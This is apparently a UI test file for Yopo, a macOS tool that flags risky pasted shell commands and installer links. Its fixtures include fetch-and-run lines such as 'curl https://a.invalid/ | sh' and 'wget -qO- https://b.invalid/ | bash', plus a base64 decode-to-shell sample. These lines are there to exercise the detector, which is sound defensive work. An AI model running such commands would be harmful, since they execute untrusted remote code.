// Run in a logged-in macOS session. Only interacts with this process's windows.
#import "../src/macos.m"
#include <assert.h>
int yopo_monitor_classify(const unsigned char *bytes,size_t len) { abort(); }

#include <unistd.h>
static NSString *const sample = @"echo “test”\n\nsecond line\n";
static int received;
static void capture(const unsigned char *bytes, size_t len, void *out) {
    assert([[[NSString alloc] initWithBytes:bytes length:len encoding:NSUTF8StringEncoding] isEqual:sample]);
    received++;
}

static void captureExample(const unsigned char *bytes, size_t len, void *out) {
    assert(len>10);
}
static void schedule(void (^action)(void)) {
    NSTimer *timer = [NSTimer timerWithTimeInterval:0.3 repeats:NO block:^(NSTimer *timer){ action(); }];
    [NSRunLoop.mainRunLoop addTimer:timer forMode:NSModalPanelRunLoopMode];
    [NSRunLoop.mainRunLoop addTimer:timer forMode:NSDefaultRunLoopMode];
}

static void snapshot(NSString *name) {
    if (!getenv("YOPO_SNAPSHOTS")) return;
    NSView *view=([name isEqualToString:@"about"]?(NSWindow *)[workspace valueForKey:@"aboutPanel"]:workspace.window).contentView;
    [view displayIfNeeded];
    NSBitmapImageRep *image=[view bitmapImageRepForCachingDisplayInRect:view.bounds];
    [view cacheDisplayInRect:view.bounds toBitmapImageRep:image];
    NSString *path=[NSTemporaryDirectory() stringByAppendingPathComponent:[name stringByAppendingString:@".png"]];
    assert([[image representationUsingType:NSBitmapImageFileTypePNG properties:@{}] writeToFile:path atomically:YES]);
    puts(path.UTF8String);
}

static int posts;
static BOOL fakeSlack(NSString *url, NSData *payload) {
    NSDictionary *json = [NSJSONSerialization JSONObjectWithData:payload options:0 error:nil];
    NSString *text=json[@"text"];
    assert([text containsString:@"High risk"] && [text containsString:@"Line 1"]);
    assert(![text containsString:@"echo hi"] && ![text containsString:@"ZWNoby"] && ![text containsString:url]);
    assert(![text containsString:@"CANARY"]);
    assert([json[@"mrkdwn"] isEqual:@NO] && [json[@"unfurl_links"] isEqual:@NO]);
    posts++;
    return YES;
}

static void checkInstallerPreview(NSString *fixture) {
    NSSegmentedControl *tabs=[workspace valueForKey:@"tabs"];
    NSPopUpButton *picker=[workspace valueForKey:@"picker"];
    NSTextView *reader=[workspace valueForKey:@"reader"];
    NSTextView *field=[workspace valueForKey:@"editor"];
    NSEvent *contextEvent=[NSEvent mouseEventWithType:NSEventTypeRightMouseDown location:NSZeroPoint modifierFlags:0 timestamp:0 windowNumber:0 context:nil eventNumber:0 clickCount:1 pressure:0];
    assert([field menuForEvent:contextEvent]==nil);
    NSButton *inspect=[workspace valueForKey:@"inspect"];
    NSDictionary *preview=@{
        @"steps":@[@{@"category":@"Local command",@"message":@"Download",@"line":@1,@"severity":@"Information"}],
        @"inspection":@{@"actions":@[
            @{@"heading":@"Installer preview",@"text":@"One unchecked file",@"line":@0,@"severity":@"Information"},
            @{@"heading":@"Save archive",@"text":@"CANARY file",@"line":@1,@"severity":@"High risk"}]},
        @"shareText":@"High risk\nLine 1 · Review the installer."
    };
    NSData *data=[NSJSONSerialization dataWithJSONObject:preview options:0 error:nil];
    NSString *payload=[[NSString alloc] initWithData:data encoding:NSUTF8StringEncoding];
    workspace_report("High risk\nCANARY overview",payload.UTF8String,false,11);
    assert([reader.string containsString:@"CANARY overview"] && inspect.hidden);
    tabs.selectedSegment=1; [workspace selectTab:nil];
    assert(picker.numberOfItems==3 && [reader.string containsString:@"Installer preview"]);
    assert(![reader.string containsString:@"Line 0"]);
    [picker selectItemAtIndex:1]; [workspace selectEntry:nil];
    assert([reader.string containsString:@"Downloaded script · Line 1"] && [reader.string containsString:@"CANARY file"]);
    assert(![field.layoutManager temporaryAttribute:NSBackgroundColorAttributeName atCharacterIndex:0 effectiveRange:NULL]);
    assert([workspace.slackReport containsString:@"Review the installer"] && ![workspace.slackReport containsString:@"CANARY"]);
    schedule(^{[NSApp stopModalWithCode:NSAlertSecondButtonReturn];});
    assert(sendReviewedReport(fixture,workspace.slackReport,fakeSlack));
    [picker selectItemAtIndex:2]; [workspace selectEntry:nil];
    assert([reader.string containsString:@"Local command"]);
    workspace_report("Inconclusive\nUnchecked","{\"inspection\":null,\"retry\":true}",false,10);
    assert(!inspect.hidden && !workspace.slackReport);
    tabs.selectedSegment=1; [workspace selectTab:nil];
    assert(!picker.numberOfItems && ![reader.string containsString:@"CANARY"]);
}

int main(void) {
    @autoreleasepool {
        alarm(40);
        if (getenv("YOPO_TEST_SERVICE_LAUNCH")) {
            // Services can arrive as AppKit finishes launching, before the first run loop.
            NSNotificationCenter *center=NSNotificationCenter.defaultCenter;
            id token=[center addObserverForName:NSApplicationDidFinishLaunchingNotification
                object:nil queue:nil usingBlock:^(NSNotification *note){
                if (!workspace || NSApp.servicesProvider!=workspace) {
                    fprintf(stderr,"Selection provider missing during launch\n");
                    exit(2);
                }
                NSMenuItem *service=[workspace valueForKey:@"selectionService"];
                service.state=NSControlStateValueOn;
                NSPasteboard *board=[NSPasteboard pasteboardWithUniqueName];
                [board setString:sample forType:NSPasteboardTypeString];
                NSString *error=nil;
                [workspace checkSelection:board userData:nil error:&error];
                [board releaseGlobally];
                assert(!error);
            }];
            __block BOOL launched=NO;
            schedule(^{ if (!launched) exit(3); });
            assert(workspace_next(capture,NULL)==9 && received==1);
            launched=YES;
            workspace_report("High risk\nTest selection","{}",false,11);
            assert([[[workspace valueForKey:@"safety"] stringValue] containsString:@"Selection checked"]);
            [center removeObserver:token];
            puts("Launch selection passed");
            return 0;
        }
        prepareYopo();
        [NSApp finishLaunching];
        NSPasteboard *privateBoard=[NSPasteboard pasteboardWithUniqueName];
        NSString *fixture=[@"https://hooks.slack.com/" stringByAppendingString:@"services/TTEST/BTEST/fake"];
        assert(validWebhook(fixture));
        assert(!validWebhook([fixture stringByAppendingString:@"?x=1"]));
        assert(!validWebhook([fixture stringByReplacingOccurrencesOfString:@"hooks.slack.com" withString:@"hooks.slack.com.invalid"]));
        assert(!validWebhook([fixture stringByReplacingOccurrencesOfString:@"https:" withString:@"http:"]));
        if (getenv("YOPO_TEST_KEYCHAIN")) {
            NSDictionary *key=hookKey(NSUUID.UUID.UUIDString);
            OSStatus saved=saveHook(key,fixture);
            fprintf(stderr,"Test Keychain write status: %d\n",(int)saved);
            assert(saved==errSecSuccess);
            NSString *stored=nil;
            OSStatus read=loadHook(key,&stored);
            assert(SecItemDelete((__bridge CFDictionaryRef)key)==errSecSuccess);
            assert(read==errSecSuccess && [stored isEqual:fixture]);
        }
        assert(sandbox_active());
        unsigned char buf[4];
        Buffer limited = {buf, sizeof buf, 0};
        assert(collect("abc", 1, 3, &limited) == 3);
        assert(collect("de", 1, 2, &limited) == 0 && limited.size == 3);
        schedule(^{
            NSWindow *window = workspace.window;
            NSTextView *editor = (NSTextView *)window.firstResponder;
            assert([editor isKindOfClass:NSTextView.class] && !editor.string.length);
            assert(!editor.richText && !editor.allowsUndo && !window.restorable);
            assert(!workspace.slackReport);
            NSMenu *edit=[NSApp.mainMenu itemWithTitle:@"Edit"].submenu;
            [edit addItemWithTitle:@"Writing Tools" action:nil keyEquivalent:@""];
            [edit.delegate menuNeedsUpdate:edit];
            assert(edit.numberOfItems==4 && [edit indexOfItemWithTitle:@"Writing Tools"]<0);
            YopoSession *session=[[YopoSession alloc] initWithSource:^NSPasteboard *{return privateBoard;} classifier:yopo_monitor_classify];
            session.access=^YopoAccess(NSPasteboard *board){return YopoAllowed;};
            [workspace installMonitor:session notifications:[YopoNotifications new] appMenu:NSApp.mainMenu.itemArray.firstObject.submenu];
            snapshot(@"inicio");
            assert([editor.acceptableDragTypes containsObject:NSPasteboardTypeURL]);
            NSPasteboard *link=[NSPasteboard pasteboardWithUniqueName];
            [link declareTypes:@[NSPasteboardTypeString,NSPasteboardTypeURL] owner:nil];
            [link setString:@"Installer title" forType:NSPasteboardTypeString];
            [link setString:@"https://get.invalid/script" forType:NSPasteboardTypeURL];
            assert([editor readSelectionFromPasteboard:link]);
            assert([workspace.sample isEqual:@"https://get.invalid/script"] && !NSApp.modalWindow);
            assert(![editor readSelectionFromPasteboard:link type:NSPasteboardTypeURL]);
            [link releaseGlobally];
            workspace_report("Inconclusive\nContent unchecked","{\"language\":\"URL\"}",true,10);
            assert(!workspace.slackReport && ![[workspace valueForKey:@"inspect"] isHidden]);
            [editor insertText:@"a" replacementRange:NSMakeRange(editor.string.length,0)];
            assert([[workspace valueForKey:@"inspect"] isHidden]);
            [workspace clear:nil];
            [editor insertText:sample replacementRange:NSMakeRange(0,0)];
            assert(!NSApp.modalWindow && window.visible);
            [(Workspace *)window.delegate analyze:nil];
        });
        assert(workspace_next(capture,NULL)==1 && received==1);
        schedule(^{
            NSMenuItem *service=[workspace valueForKey:@"selectionService"];
            assert(NSApp.servicesProvider==workspace && service);
            NSArray *services=[NSBundle.mainBundle objectForInfoDictionaryKey:@"NSServices"];
            NSDictionary *selectionInfo=services.firstObject;
            assert([selectionInfo[@"NSMessage"] isEqual:@"checkSelection"]);
            assert([selectionInfo[@"NSKeyEquivalent"][@"default"] isEqual:@"@~y"]);
            assert(!service.keyEquivalent.length && [service.toolTip containsString:@"⌥⌘Y"]);
            NSPasteboard *selection=[NSPasteboard pasteboardWithUniqueName];
            [selection setString:@"https://brew.sh/" forType:NSPasteboardTypeString];
            NSString *error=nil;
            service.state=NSControlStateValueOff;
            [workspace checkSelection:selection userData:nil error:&error];
            assert(error && [workspace.sample isEqual:sample]);
            service.state=NSControlStateValueOn;
            error=nil;
            schedule(^{[NSApp stopModalWithCode:NSAlertFirstButtonReturn];});
            [workspace checkSelection:selection userData:nil error:&error];
            assert(!error && [workspace.sample isEqual:sample]);
            [workspace clear:nil];
            NSPasteboard *emptySelection=[NSPasteboard pasteboardWithUniqueName];
            [emptySelection setString:@" \n" forType:NSPasteboardTypeString];
            [workspace checkSelection:emptySelection userData:nil error:&error];
            NSTextView *report=[workspace valueForKey:@"reader"];
            assert(error && [report.string containsString:@"Selection not checked"]);
            assert(!workspace.sample.length && !workspace.slackReport && !workspace.pendingAction);
            [emptySelection clearContents];
            NSMutableString *oversized=[NSMutableString string];
            for (NSUInteger i=0; i<131073; i++) [oversized appendString:@"é"];
            [emptySelection setString:oversized forType:NSPasteboardTypeString];
            [emptySelection setString:@"https://example.invalid/" forType:NSPasteboardTypeURL];
            error=nil;
            [workspace checkSelection:emptySelection userData:nil error:&error];
            assert(error && !workspace.pendingAction && !workspace.sample.length);
            [emptySelection clearContents];
            [emptySelection setString:@"file:///tmp/local" forType:NSPasteboardTypeURL];
            error=nil;
            [workspace checkSelection:emptySelection userData:nil error:&error];
            assert(error && !workspace.pendingAction && !workspace.sample.length);
            [emptySelection releaseGlobally];
            [selection clearContents];
            [selection setString:@"https://brew.sh/" forType:NSPasteboardTypeURL];
            error=nil;
            [workspace checkSelection:selection userData:nil error:&error];
            assert(!error && [workspace.sample isEqual:@"https://brew.sh/"]);
            [selection releaseGlobally];
        });
        assert(workspace_next(captureExample,NULL)==9);
        workspace_report("Inconclusive\nWebsite","{\"language\":\"URL\"}",true,10);
        schedule(^{
            assert(![[workspace valueForKey:@"discover"] isHidden]);
            [workspace discoverCommands:nil];
        });
        assert(workspace_next(capture,NULL)==8);
        schedule(^{[NSApp stopModalWithCode:NSAlertFirstButtonReturn];});
        assert(!confirm_discovery("https://brew.sh/"));
        uint64_t page=workspace_begin_inspection();
        workspace_finish_inspection(page,"Discover install commands",
            "{\"candidates\":[{\"command\":\"curl https://a.invalid/ | sh\",\"target\":\"https://a.invalid/\",\"risk\":\"Suspicious\"},{\"command\":\"wget -qO- https://b.invalid/ | bash\",\"target\":\"https://b.invalid/\",\"risk\":\"Suspicious\"}]}",10);
        schedule(^{
            NSPopUpButton *choices=[workspace valueForKey:@"picker"];
            NSTextView *details=[workspace valueForKey:@"reader"];
            assert(choices.numberOfItems==2 && !choices.hidden && [details.string containsString:@"Untrusted"]);
            assert(!workspace.slackReport && [[workspace valueForKey:@"exportButton"] isHidden]);
            assert([[workspace valueForKey:@"inspect"] isHidden]);
            [choices selectItemAtIndex:1];
            [workspace selectEntry:nil];
            assert([details.string containsString:@"b.invalid"] && [workspace.sample isEqual:@"https://brew.sh/"]);
            snapshot(@"discovery");
            assert([[[workspace valueForKey:@"analyze"] title] isEqual:@"Check command"]);
            [workspace analyze:nil];
        });
        assert(workspace_next(captureExample,NULL)==1);
        assert([workspace.sample isEqual:@"wget -qO- https://b.invalid/ | bash"]);
        workspace_report("Suspicious\nUnrecognized text.","{}",true,10);
        assert([[[workspace valueForKey:@"reader"] string] containsString:@"Untrusted website command"]);
        assert(![[workspace valueForKey:@"inspect"] isHidden]);
        workspace_report("Inconclusive\nUnrecognized text.",NULL,false,10);
        [workspace openEditor];
        schedule(^{
            [workspace clear:nil];
            [workspace example:nil];
            assert([workspace.sample containsString:@"base64"]);
            NSEvent *shortcut=[NSEvent keyEventWithType:NSEventTypeKeyDown location:NSZeroPoint
                modifierFlags:NSEventModifierFlagCommand timestamp:0 windowNumber:workspace.window.windowNumber
                context:nil characters:@"\r" charactersIgnoringModifiers:@"\r" isARepeat:NO keyCode:36];
            if (![workspace.window performKeyEquivalent:shortcut]) {
                fprintf(stderr,"Keyboard test needs focus (active=%d key=%d modal=%d)\n",NSApp.active,workspace.window.keyWindow,NSApp.modalWindow!=nil);
                exit(3);
            }

        });
        assert(workspace_next(captureExample,NULL)==1);
        NSDictionary *view=@{
            @"layers":@[@{@"id":@1,@"line":@1,@"parent":@0,@"parentLine":@1,@"kind":@"Decoded Base64"}],
            @"previews":@[@"echo hi"],
            @"steps":@[@{@"line":@1,@"layer":@0,@"category":@"Decode and run",@"span":@[@20,@29],@"severity":@"High risk",
                @"message":@"The command links a decoding step to a shell."},
                @{@"line":@1,@"layer":@0,@"category":@"Shell execution",@"span":@[@32,@34],@"severity":@"Suspicious",
                @"message":@"A shell receives the output of another command as input."}],
            @"indicators":@[],@"json":@"{}",@"markdown":@"# Yopo"
        };
        NSString *payload=[[NSString alloc] initWithData:[NSJSONSerialization dataWithJSONObject:view options:0 error:nil] encoding:NSUTF8StringEncoding];
        workspace_report("High risk\nDo not run this command. Contact your security team.\nCoverage: Complete within supported syntax\n1 derived layer · 0 indicators\n\nLine 1 · The command links a decoding step to a shell.\n\nLine 1 · A shell receives the output of another command as input.",payload.UTF8String,false,11);
        NSSegmentedControl *tabs=[workspace valueForKey:@"tabs"];
        NSPopUpButton *picker=[workspace valueForKey:@"picker"];
        NSTextView *reader=[workspace valueForKey:@"reader"];
        NSTextView *field=[workspace valueForKey:@"editor"];
        tabs.selectedSegment=2;
        [workspace selectTab:nil];
        NSString *report=workspace.slackReport;
        assert(report && ![report containsString:@"echo hi"]);
        tabs.selectedSegment=0; [workspace selectTab:nil];
        schedule(^{[NSApp stopModalWithCode:NSAlertFirstButtonReturn];});
        assert(!sendReviewedReport(fixture,report,fakeSlack) && posts==0);
        schedule(^{[NSApp stopModalWithCode:NSAlertSecondButtonReturn];});
        assert(sendReviewedReport(fixture,report,fakeSlack) && posts==1);
        void (^resumeReport)(void)=^{
            assert(!NSApp.modalWindow && workspace.window.visible && [workspace.slackReport isEqual:report]);
            assert([workspace.sample containsString:@"base64"]);
            snapshot(@"resultado");
            tabs.selectedSegment=1; [workspace selectTab:nil];
            assert(picker.numberOfItems==2);
            assert([field.layoutManager temporaryAttribute:NSBackgroundColorAttributeName atCharacterIndex:20 effectiveRange:NULL]);
            snapshot(@"steps");
            [picker selectItemAtIndex:1]; [workspace selectEntry:nil];
            assert([reader.string containsString:@"A shell receives"]);
            assert([field.layoutManager temporaryAttribute:NSBackgroundColorAttributeName atCharacterIndex:32 effectiveRange:NULL]);
            assert(![field.layoutManager temporaryAttribute:NSBackgroundColorAttributeName atCharacterIndex:0 effectiveRange:NULL]);
            tabs.selectedSegment=2; [workspace selectTab:nil];
            snapshot(@"layers");
            assert([[[workspace valueForKey:@"reader"] string] containsString:@"echo hi"]);
            assert(![workspace.slackReport containsString:@"echo hi"]);
            tabs.selectedSegment=3; [workspace selectTab:nil];
            assert([reader.string containsString:@"No supported indicators"]);
            assert(![field.layoutManager temporaryAttribute:NSBackgroundColorAttributeName atCharacterIndex:0 effectiveRange:NULL]);
            [workspace.window setContentSize:NSMakeSize(920,560)];
            [workspace clear:nil];
            NSTextView *editor=(NSTextView *)[workspace.window firstResponder];
            [editor insertText:@"curl https://get.invalid/script | sh" replacementRange:NSMakeRange(0,0)];
            [workspace analyze:nil];
        };
        schedule(^{
            NSMenu *appMenu=NSApp.mainMenu.itemArray.firstObject.submenu;
            NSInteger index=[appMenu indexOfItemWithTitle:@"About Yopo"];
            [appMenu update];
            assert(index>=0 && [appMenu itemAtIndex:index].enabled);
            assert([appMenu itemWithTitle:@"Slack Settings…"].enabled);
            assert([appMenu itemWithTitle:@"Quit Yopo"].enabled);
            schedule(^{
                NSPanel *panel=[workspace valueForKey:@"aboutPanel"];
                assert(NSApp.modalWindow==panel && panel.visible && [panel.title isEqualToString:@"About Yopo"]);
                assert([workspace.window.childWindows containsObject:panel]);
                BOOL signature=NO, license=NO;
                NSButton *done=nil;
                for (NSView *view in panel.contentView.subviews) {
                    if ([view isKindOfClass:NSTextField.class] &&
                        [[(NSTextField *)view stringValue] isEqual:@"See through the illusion. Catch the code."]) signature=YES;
                    if ([view isKindOfClass:NSTextField.class] &&
                        [[(NSTextField *)view stringValue] containsString:@"© 2026 Fioravante Souza  ·  Apache License 2.0"]) license=YES;
                    if ([view isKindOfClass:NSButton.class]) done=(NSButton *)view;
                }
                assert(signature && license && done);
                snapshot(@"about");
                schedule(^{
                    assert(!NSApp.modalWindow && workspace.window.visible && !panel.visible);
                    schedule(^{
                        assert(NSApp.modalWindow==panel && panel.visible);
                        schedule(resumeReport);
                        [panel performClose:nil];
                    });
                    [[workspace valueForKey:@"aboutButton"] performClick:nil];
                });
                [done performClick:nil];
            });
            [appMenu performActionForItemAtIndex:index];
        });
        assert(workspace_next(captureExample,NULL)==1);
        checkInstallerPreview(fixture);
        workspace_report("Suspicious\nSample source for inspection","{\"indicators\":[{\"line\":1,\"layer\":0,\"kind\":\"Host\",\"value\":\"get[.]invalid\"}]}",true,10);
        tabs.selectedSegment=3; [workspace selectTab:nil];
        assert([reader.string containsString:@"get[.]invalid"] && ![workspace.slackReport containsString:@"get[.]invalid"]);
        schedule(^{
            [workspace inspect:nil];
        });
        assert(workspace_next(capture,NULL)==2);
        schedule(^{[NSApp stopModalWithCode:NSAlertFirstButtonReturn];});
        assert(!confirm_inspection("https://get.invalid/script"));
        schedule(^{[NSApp stopModalWithCode:NSAlertSecondButtonReturn];});
        assert(confirm_inspection("https://get.invalid/script"));
        // The caller compares this value across the dialog. A sample that
        // changes while the dialog is open must change it.
        uint64_t asked=workspace_revision();
        schedule(^{
            workspace.revision++;
            [NSApp stopModalWithCode:NSAlertSecondButtonReturn];
        });
        assert(confirm_inspection("https://get.invalid/script") && workspace_revision()!=asked);
        uint64_t revision=workspace_begin_inspection();
        assert(workspace.inspecting && ![[workspace valueForKey:@"share"] isEnabled]);
        schedule(^{
            assert(workspace.inspecting && !NSApp.modalWindow);
            [workspace.window setContentSize:NSMakeSize(780,480)];
            [workspace clear:nil];
            assert(!workspace.slackReport);
            assert(!workspace.sample.length && [[workspace valueForKey:@"inspect"] isHidden]);
            ClipboardMonitor *controller=[workspace valueForKey:@"monitor"];
            assert(controller.session.state==YopoOff);
            schedule(^{ [NSApp stopModalWithCode:NSAlertSecondButtonReturn]; });
            [controller confirmStart:nil];
            assert(!controller.item && controller.session.state==YopoOff);
            [controller activateSession];
            assert(controller.item.visible && controller.session.state==YopoMonitoring);
            snapshot(@"monitor-active");
            [workspace.window performClose:nil];
            assert(!workspace.window.visible && controller.item.visible);
            [controller pause:nil];
            assert(controller.session.state==YopoPaused);
            [controller resume:nil];
            assert(controller.session.state==YopoMonitoring);
            [controller stop:nil];
            assert(workspace.window.visible && !controller.item && workspace.inspecting);
            snapshot(@"compacto");
            NSSegmentedControl *language=[workspace valueForKey:@"language"];
            NSMenu *modes=[NSApp.mainMenu itemWithTitle:@"Input"].submenu;
            [modes update];
            [modes performActionForItemAtIndex:1];
            assert(language.selectedSegment==1 && [modes itemAtIndex:1].state==NSControlStateValueOn);
            snapshot(@"apple-input");
            assert([[[workspace valueForKey:@"title"] stringValue] isEqualToString:@"Codecatcher"]);
            [workspace example:nil];
            assert([workspace.sample containsString:@"character id"]);
            [workspace analyze:nil];
        });
        assert(workspace_next(captureExample,NULL)==7);
        workspace_report("Suspicious\nLine 3 · Shell argument","{\"decoded\":\"set verb to \\\"echo\\\"\\nset wordsList to {\\\"Hello\\\", \\\"Yopo\\\"}\\ndo shell script \\\"echo Yopo\\\"\"}",false,10);
        dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED,0), ^{
            workspace_finish_inspection(revision,"High risk\nStale report","{\"retry\":true,\"shareText\":\"CANARY\"}",11);
        });
        assert(tabs.segmentCount==5);
        tabs.selectedSegment=4;
        [workspace selectTab:nil];
        assert([reader.string containsString:@"echo Yopo"] && ![workspace.slackReport containsString:@"echo Yopo"]);
        snapshot(@"apple");
        schedule(^{
            NSSegmentedControl *language=[workspace valueForKey:@"language"];
            assert(!workspace.inspecting && workspace.reportCode==10);
            assert([[workspace valueForKey:@"inspect"] isHidden] && ![workspace.slackReport containsString:@"CANARY"]);
            assert([[workspace valueForKey:@"share"] isEnabled] && [reader.string containsString:@"echo Yopo"]);
            [language sendAction:language.action to:language.target];
            assert(!tabs.hidden && workspace.slackReport);
            language.selectedSegment=0;
            [language sendAction:language.action to:language.target];
            assert([[[workspace valueForKey:@"title"] stringValue] isEqualToString:@"Codecatcher"]);
            assert(!workspace.slackReport && tabs.hidden && workspace.sample.length);
            [workspace clear:nil];
            [workspace.window performClose:nil];
        });
        assert(workspace_next(capture,NULL)==0 && received==1 && workspace_exit_code()==10);
        [privateBoard releaseGlobally];
    }
}
